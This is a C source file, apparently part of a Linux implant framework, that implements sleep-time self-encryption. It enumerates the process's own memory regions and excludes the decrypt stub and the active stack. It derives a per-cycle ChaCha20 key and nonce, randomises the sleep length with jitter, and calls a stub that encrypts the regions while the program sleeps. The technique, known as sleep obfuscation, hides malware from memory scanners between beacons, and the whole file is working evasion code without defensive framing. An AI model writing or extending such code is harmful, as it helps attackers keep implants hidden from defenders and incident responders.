#include "sleep_engine.h"
#include "decrypt_stub_self.h"
#include "region_tracker.h"
#include "../crypto/key_derive.h"
#include "../crypto/chacha20.h"
#include "../common/log.h"
#include "../common/types.h"
#include "../common/syscall_raw.h"

#include <sys/mman.h>
#include <stddef.h>

static void apn_wipe(void *buf, size_t n)
{
    volatile byte_t *p = (volatile byte_t *)buf;
    while (n--) *p++ = 0;
}

#define APN_STUB_STACK_SIZE 4096

extern char __apn_decrypt_stub_start[];
extern char __apn_decrypt_stub_end[];

extern const ptrdiff_t   __rseq_offset __attribute__((weak));
extern const unsigned int __rseq_size  __attribute__((weak));

static unsigned long jitter_pre(unsigned long base, uint32_t pct)
{
    if (pct == 0) return base;
    unsigned long delta = (base * (unsigned long)pct) / 100UL;
    if (delta == 0) return base;

    uint32_t r = 0;
    if (sys_getrandom(&r, sizeof(r), 0) != (ssize_t)sizeof(r))
        return base;

    unsigned long range = 2UL * delta + 1UL;
    long off = (long)(r % range) - (long)delta;
    long result = (long)base + off;
    if (result < 1) result = 1;
    return (unsigned long)result;
}

apn_error_t apn_sleep_cycle_self(unsigned int seconds, uint32_t jitter_pct)
{

    void *stub_stack_base = sys_mmap(NULL, APN_STUB_STACK_SIZE,
                                     PROT_READ | PROT_WRITE,
                                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (APN_IS_ERR(stub_stack_base))
    {
        LOG_ERR("sleep_cycle_self: stub stack sys_mmap failed errno=%ld",
                -(long)stub_stack_base);
        return APN_ERR_MAP_FAILED;
    }
    void *stub_stack_top = (byte_t *)stub_stack_base + APN_STUB_STACK_SIZE;

    region_list_t regions;
    apn_error_t ret = region_track_exclude(&regions,
                                           __apn_decrypt_stub_start,
                                           __apn_decrypt_stub_end);
    if (ret != APN_OK)
    {
        LOG_ERR("sleep_cycle_self: region_track_exclude failed: %d", ret);
        sys_munmap(stub_stack_base, APN_STUB_STACK_SIZE);
        return ret;
    }

    unsigned long user_rsp;
    __asm__ volatile("mov %%rsp, %0" : "=r"(user_rsp));

    {
        unsigned long stub_lo = (unsigned long)stub_stack_base;
        unsigned long stub_hi = stub_lo + APN_STUB_STACK_SIZE;
        region_list_t out;
        out.count = 0;

        for (size_t i = 0; i < regions.count; i++)
        {
            unsigned long r_lo = (unsigned long)regions.regions[i].addr;
            unsigned long r_hi = r_lo + regions.regions[i].size;
            int prot           = regions.regions[i].prot;

            if (user_rsp >= r_lo && user_rsp < r_hi) continue;

            if (stub_hi <= r_lo || stub_lo >= r_hi)
            {
                out.regions[out.count++] = regions.regions[i];
                continue;
            }

            if (r_lo < stub_lo)
            {
                out.regions[out.count].addr = (void *)r_lo;
                out.regions[out.count].size = stub_lo - r_lo;
                out.regions[out.count].prot = prot;
                out.count++;
            }
            if (stub_hi < r_hi)
            {
                out.regions[out.count].addr = (void *)stub_hi;
                out.regions[out.count].size = r_hi - stub_hi;
                out.regions[out.count].prot = prot;
                out.count++;
            }
        }
        regions = out;
    }

    apn_rseq_info_t rseq_info;
    rseq_info.addr = (void *)0;
    rseq_info.len  = 0;
    rseq_info.sig  = APN_RSEQ_SIG;
    if (&__rseq_size != (void *)0 && __rseq_size != 0)
    {
        unsigned long fs_base = 0;
        if (sys_arch_prctl(APN_ARCH_GET_FS, &fs_base) == 0)
        {
            rseq_info.addr = (void *)(fs_base + __rseq_offset);
            rseq_info.len  = __rseq_size;
        }
    }

    byte_t key[APN_CHACHA20_KEY_LEN];
    ret = key_derive_per_cycle(key);
    if (ret != APN_OK)
    {
        LOG_ERR("sleep_cycle_self: key_derive failed: %d", ret);
        sys_munmap(stub_stack_base, APN_STUB_STACK_SIZE);
        return ret;
    }

    byte_t nonce[APN_CHACHA20_NONCE_LEN];
    {
        size_t got = 0;
        while (got < sizeof(nonce))
        {
            ssize_t n = sys_getrandom(nonce + got, sizeof(nonce) - got, 0);
            if (n < 0)
            {
                LOG_ERR("sleep_cycle_self: sys_getrandom(nonce) failed errno=%ld",
                        -(long)n);
                apn_wipe(key, sizeof(key));
                sys_munmap(stub_stack_base, APN_STUB_STACK_SIZE);
                return APN_ERR_MAP_FAILED;
            }
            got += (size_t)n;
        }
    }

    unsigned long actual = jitter_pre((unsigned long)seconds, jitter_pct);

    LOG_INFO("sleep_cycle_self: encrypting %zu fragments for %lu s "
             "(rseq=%s)", regions.count, actual,
             rseq_info.len ? "active" : "inactive");

    ret = apn_full_cycle_stub_entry(stub_stack_top, &regions, key, nonce,
                                    actual, &rseq_info);

    apn_wipe(key, sizeof(key));
    apn_wipe(nonce, sizeof(nonce));
    sys_munmap(stub_stack_base, APN_STUB_STACK_SIZE);

    if (ret != APN_OK)
    {
        LOG_ERR("sleep_cycle_self: stub returned %d", ret);
        return ret;
    }
    LOG_INFO("sleep_cycle_self complete");
    return APN_OK;
}
